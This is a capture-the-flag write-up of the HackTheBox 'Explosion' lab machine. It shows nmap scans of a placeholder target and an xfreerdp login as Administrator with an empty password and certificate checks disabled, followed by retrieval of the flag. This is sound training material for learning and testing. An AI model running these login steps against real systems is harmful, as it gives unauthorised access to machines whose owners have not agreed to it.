# Explosion — HackTheBox Starting Point

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/starting-point-tier-0](https://imagitech.online/writeups/hackthebox/starting-point-tier-0)

Explosion demonstrates how remote desktop protocols with default administrative accounts and missing passwords provide direct graphical footholds.

- **Target service:** RDP (`3389/tcp`)
- **Key vulnerability:** Remote Desktop Protocol is exposed and configured with the default `Administrator` account allowing authentication with an empty password.

## Enumeration

Scan the target to identify open ports and service versions:

```bash
nmap -sV -sC <TARGET_IP>
```

Focus specifically on the default RDP port:

```bash
nmap -p 3389 -sV <TARGET_IP>
```

## Exploitation

Connect to the target desktop using FreeRDP (`xfreerdp`):

```bash
xfreerdp /v:<TARGET_IP> /u:Administrator /p:'' /cert:ignore
```

If prompted interactively for a password:

```bash
xfreerdp /v:<TARGET_IP> /u:Administrator /cert:ignore
```

> [!TIP]
> **FreeRDP Flag Breakdown**
> - `/v:<TARGET_IP>`: Specifies the target IP or hostname.
> - `/u:Administrator`: Sets the login username to `Administrator`.
> - `/p:''`: Explicitly passes an empty string as the password.
> - `/cert:ignore`: Bypasses TLS/SSL certificate validation errors.

Once logged in, locate the flag file on the Administrator desktop and submit it.

![Explosion Pwned, 150 XP Earned](../../screenshots/explosion-solved.png)
